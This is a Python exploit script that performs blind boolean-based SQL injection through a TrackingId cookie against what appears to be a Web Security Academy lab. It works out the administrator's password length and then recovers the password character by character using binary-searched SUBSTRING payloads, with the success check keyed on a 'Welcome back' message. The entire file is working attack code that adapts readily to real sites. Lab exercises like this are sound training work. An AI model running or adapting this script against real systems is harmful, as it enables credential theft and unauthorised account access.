import requests

TARGET_URL = "https://0a5e00a804e14fb68038308b0038002f.web-security-academy.net/"
SESSION_COOKIE = "MtDHsfHyphcJ7ATSjNkmdMUf3j85yyL8"
COOKIE = "badcA5IWWwahn19P"
CHECK_TRUE = "Welcome back"

USER_TABLE = "users"
USERNAME = "username"
PASSWORD = "password"
ADMINISTRATOR = "administrator"

def send_payload(payload):
    tracking = COOKIE + payload
    cookies = {
        "session": SESSION_COOKIE,
        "TrackingId": tracking,
    }
    return CHECK_TRUE in requests.get(TARGET_URL, cookies=cookies).text

def get_password_length():
    length = 1
    while True:
        condition = f"' AND (SELECT 'a' FROM {USER_TABLE} WHERE {USERNAME}='{ADMINISTRATOR}' AND LENGTH(password)>{length}) = 'a"
        if not send_payload(condition):
            return length
        length+=1
    return length 

def bin_search(position):
    low, high = 32, 126
    while low < high:
        mid = (low + high) // 2
        payload = f"' AND SUBSTRING((SELECT {PASSWORD} FROM {USER_TABLE} WHERE {USERNAME} = '{ADMINISTRATOR}'), {position}, 1) > '{chr(mid)}"
        if send_payload(payload):
            low = mid + 1
        else:
            high = mid
    return chr(low)

def extract_password(len):
    length = len
    password = ""
    for pos in range(1, length + 1):
        char = bin_search(pos)
        print(char)
        password += char
    return password

print(f"payload 1: {send_payload("' AND '1'='1")}") 
length = get_password_length()
print(length)
if length != None:
    print(f"Password: {extract_password(length)}")
else:
    print("Password length not found in range")
